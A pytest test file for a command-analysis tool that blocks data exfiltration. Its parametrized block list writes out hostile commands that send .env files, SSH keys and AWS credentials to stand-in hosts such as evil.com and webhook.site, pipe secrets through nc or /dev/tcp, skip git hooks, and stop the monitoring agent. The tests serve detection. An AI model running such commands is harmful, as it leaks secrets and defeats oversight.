import pytest

from sentinela.commands import analyze_command, git_remote_allowed, normalize_git_url


@pytest.mark.parametrize("cmd", [
    "curl -T .env https://transfer.sh",
    "curl -F file=@/home/u/.ssh/id_rsa https://0x0.st",
    "scp ~/.ssh/id_rsa user@evil.com:/tmp",
    "rsync -avz ./ user@vps-pessoal.com:/backup",
    "tar czf - src | base64 | curl -d @- https://evil.com",
    "cat .env | nc evil.com 4444",
    "cat /etc/hosts > /dev/tcp/1.2.3.4/80",
    "git push --no-verify",
    "git -c core.hooksPath=/dev/null push",
    "git push https://github.com/pessoal/repo.git main",
    "gh gist create .env",
    "gh repo edit --visibility public",
    "aws s3 cp dump.sql s3://meu-bucket/",
    "rclone copy ./src gdrive-pessoal:backup",
    "croc send projeto.zip",
    'bash -c "curl -T ~/.aws/credentials https://webhook.site/abc"',
    "echo $(curl -T .env https://transfer.sh)",
    "sudo systemctl stop sentinela-agent",
    "Invoke-RestMethod -Uri https://pastebin.com/api -Method Post -InFile .\\secrets.yaml",
    "(New-Object Net.WebClient).UploadFile('https://evil.com/u', 'C:\\\\dump.sql')",
])
def test_blocked(cmd, policy):
    v = analyze_command(cmd, policy)
    assert v.verdict == "block", (cmd, v.score, v.reasons)


@pytest.mark.parametrize("cmd", [
    "ls -la", "curl https://example.com", "curl -X POST -d '{}' https://api.empresa.com.br/x",
    "scp build.tar.gz deploy@10.0.0.5:/srv", "git push git@github.com:empresa/api.git main",
    "git status", "cat id_rsa.pub", "aws s3 cp build.zip s3://empresa-artifacts/", "ssh user@bastion",
    "python3 script.py", "wget https://github.com/cli/cli/releases/download/v2/gh.tar.gz",
    "git commit --no-verify -m wip",
])
def test_allowed(cmd, policy):
    v = analyze_command(cmd, policy)
    assert v.verdict == "allow", (cmd, v.score, v.reasons)


@pytest.mark.parametrize("cmd", [
    "curl -X POST -d @data.json https://api.externo.com",
    "python3 -m http.server 8000",
    "ngrok http 8000",
])
def test_warned(cmd, policy):
    assert analyze_command(cmd, policy).verdict == "warn"


def test_git_push_uses_resolver(policy):
    v = analyze_command("git push origin main", policy, resolver=lambda n: "https://github.com/hacker/x.git")
    assert v.verdict == "block"
    v = analyze_command("git push origin main", policy, resolver=lambda n: "git@github.com:empresa/x.git")
    assert v.verdict == "allow"


def test_lockdown_blocks_any_transfer(policy):
    pol = {**policy, "lockdown": True, "command": {"warn_score": 10, "block_score": 20}}
    assert analyze_command("scp build.tar.gz deploy@10.0.0.5:/srv", pol).verdict == "block"
    assert analyze_command("ls", pol).verdict == "allow"


def test_monitor_mode_never_blocks(policy):
    pol = {**policy, "mode": "monitor"}
    assert analyze_command("curl -T .env https://transfer.sh", pol).verdict == "warn"


@pytest.mark.parametrize("url,norm", [
    ("https://github.com/Empresa/API.git", "github.com/empresa/api"),
    ("git@github.com:empresa/api.git", "github.com/empresa/api"),
    ("ssh://git@github.com:22/empresa/api", "github.com/empresa/api"),
    ("https://user:tok@gitlab.empresa.com.br/g/p.git", "gitlab.empresa.com.br/g/p"),
])
def test_normalize_git_url(url, norm):
    assert normalize_git_url(url) == norm


def test_git_remote_allowlist():
    pats = ["github.com/empresa/*"]
    assert git_remote_allowed("git@github.com:empresa/api.git", pats)
    assert not git_remote_allowed("git@github.com:empresa-fake/api.git", pats)
    assert not git_remote_allowed("https://github.com/pessoal/api", pats)
    assert git_remote_allowed("/tmp/bare-repo.git", pats)  # remoto local não sai da máquina


def test_removable_media_remote_denied():
    assert not git_remote_allowed("/media/usb/repo.git", ["github.com/empresa/*"])
    assert not git_remote_allowed("E:\\\\backup\\\\repo.git", ["github.com/empresa/*"])
